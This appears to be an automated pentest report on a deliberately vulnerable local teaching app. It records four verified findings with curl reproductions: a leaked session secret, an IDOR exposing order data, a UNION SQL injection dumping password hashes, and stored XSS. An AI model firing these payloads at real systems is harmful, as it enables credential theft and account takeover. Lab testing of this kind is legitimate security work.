# Redline engagement report

| | |
|---|---|
| Run | `2026-12-25T14-42-52-362Z` |
| Target | `http://127.0.0.1:4010` (local teaching target) |
| Model | `deepseek-v4.1-flash` via `https://api.particle.ai/v1` |
| Started | 2026-12-25T14:42:52.385Z |
| Wall clock | 79.6s |
| Requests | 9 / 120 |
| Findings | 4 |
| Protected | 1 |

## Findings (4)

### 1. Unauthenticated /admin/debug discloses SESSION_SECRET and internal config — CRITICAL

- **Route:** `/admin/debug`
- **Transcript:** `tx_2026-12-25T14-42-52_001`
- **Request:** `GET /admin/debug HTTP/1.1`
- **Status:** 200 · 2ms

Response evidence (first 300 chars):

```text
{"app":"redline-supply","version":"2.4.1","env":"development","node":"v26.7.0","uptimeSeconds":35,"db":{"engine":"sqlite","path":"/Users/shk/experiments/redline/target/seed.sql","tables":["users","orders","notes"]},"config":{"SESSION_SECRET":"rl_dev_session_9f2c1a7b4e8d0356","FEATURE_FLAGS":{"refund
```

**Why this proves it:** The unauthenticated GET /admin/debug returns a 200 JSON body containing the literal signing secret `"SESSION_SECRET":"rl_dev_session_9f2c1a7b4e8d0356"` alongside the SQLite path `/Users/shk/experiments/redline/target/seed.sql` and feature flags, allowing session-cookie forgery for any user.

```bash
curl -s http://127.0.0.1:4010/admin/debug
```

_Proof marker machine-checked against the transcript: `"SESSION_SECRET":"rl_dev_session_9f2c1a7b4e8d0356"`_

### 2. IDOR: unauthenticated access to any order's PII via GET /api/orders/:id — HIGH

- **Route:** `/api/orders/:id`
- **Transcript:** `tx_2026-12-25T14-42-52_002`
- **Request:** `GET /api/orders/1003 HTTP/1.1`
- **Status:** 200 · 3ms

Response evidence (first 300 chars):

```text
{"session":null,"order":{"id":1003,"user_id":2,"item":"Rackmount UPS 1500VA","amount_cents":41900,"shipping_address":"9 Foundry Lane, Austin TX","card_last4":"1881","created_at":"2026-11-11T12:40:00Z"}}
```

**Why this proves it:** The handler returns the full order record without comparing order.user_id to the session user — the response has `"session":null` yet still discloses `"shipping_address":"9 Foundry Lane, Austin TX"` and `"card_last4":"1881"` for order 1003 owned by user_id 2.

```bash
curl -s http://127.0.0.1:4010/api/orders/1003
```

_Proof marker machine-checked against the transcript: `"shipping_address":"9 Foundry Lane, Austin TX"`_

### 3. UNION-based SQL injection in /api/search q parameter exposes user credentials — CRITICAL

- **Route:** `/api/search`
- **Transcript:** `tx_2026-12-25T14-42-52_003`
- **Request:** `GET /api/search?q=%27%20UNION%20SELECT%20email,password_hash,role%20FROM%20users%20--%20 HTTP/1.1`
- **Status:** 200 · 2ms

Response evidence (first 300 chars):

```text
{"query":"SELECT id, item, amount_cents FROM orders WHERE item LIKE '%' UNION SELECT email,password_hash,role FROM users -- %' LIMIT 25","count":12,"rows":[{"id":1001,"item":"Kestrel mechanical keyboard","amount_cents":18900},{"id":1002,"item":"Nocturne headphones","amount_cents":24900},{"id":1003,"
```

**Why this proves it:** The q value is concatenated into the SQL text (echoed back as `WHERE item LIKE '%' UNION SELECT email,password_hash,role FROM users -- %'`) and the injected UNION branch executes, returning user records with `"id":"admin@redline.local","item":"0c8b7c3bddd5b0c9d2bcf35d4bda7827"` — password hashes and roles leaked alongside order rows.

```bash
curl -s 'http://127.0.0.1:4010/api/search?q=%27%20UNION%20SELECT%20email,password_hash,role%20FROM%20users%20--%20'
```

_Proof marker machine-checked against the transcript: `"id":"admin@redline.local","item":"0c8b7c3bddd5b0c9d2bcf35d4bda7827"`_

### 4. Stored XSS via unescaped note body rendered as HTML in GET /api/notes/:id — HIGH

- **Route:** `/api/notes/:id`
- **Transcript:** `tx_2026-12-25T14-42-52_009`
- **Request:** `GET /api/notes/5 HTTP/1.1`
- **Status:** 200 · 3ms

Response evidence (first 300 chars):

```text
<html><body>
<h2>Note #5</h2>
<p>by attacker · 2026-12-25T14:44:03.242Z</p>
<div class="note-body"><script>alert(1)</script></div>
</body></html>
```

**Why this proves it:** The handler interpolates the stored note body directly into an HTML document served with res.type('html') and no escaping, so the payload is returned as live markup: `<script>alert(1)</script>` appears verbatim inside `<div class="note-body">`.

```bash
curl -s http://127.0.0.1:4010/api/notes/5
```

_Proof marker machine-checked against the transcript: `<script>alert(1)</script>`_

## Protected (1)

Routes that looked exploitable and refused. These are outcomes too.

- **`/admin/stats`** — HTTP 403 · `tx_2026-12-25T14-42-52_004`
  - HTTP 403 — the route refused access; no sensitive data returned
  - Request: `GET /admin/stats HTTP/1.1`

## Hypotheses

| Route | Status | Attempts | Reasoning |
|---|---|---|---|
| `GET /admin/debug` | verified | 1 | The handler at server.ts:138 returns version, filesystem paths, feature flags and the literal SESSION_SECRET with no aut |
| `GET /api/orders/:id` | verified | 1 | The handler at server.ts:93 queries orders by req.params.id and returns shipping_address and card_last4 while only readi |
| `GET /api/search` | verified | 1 | The q parameter is interpolated directly into the SQL string (`WHERE item LIKE '%${q}%'`) with no parameterisation, so a |
| `GET /admin/stats` | protected | 1 | This admin route is guarded by an X-Internal header plus a per-boot HMAC signature (signInternal over method:path) that  |
| `POST /api/notes` | refuted | 3 | The POST handler inserts the `body` field verbatim into the notes table and GET /api/notes/:id later renders it as unesc |
| `GET /api/notes/:id` | verified | 2 | Stored XSS: the handler builds an HTML response by interpolating note.body (and note.author) directly into the markup wi |

## Scope and method

- Recon parsed 10 real routes from `target/server.ts`.
- 9 HTTP transcripts recorded under `runs/2026-12-25T14-42-52-362Z/transcripts.jsonl`.
- Every finding is backed by a 2xx transcript whose body contains the quoted marker.
- 401/403 responses cannot become findings; they are recorded as protected.
- The target is a deliberately vulnerable app shipped in this repo. This is a teaching lab, not a scanner.
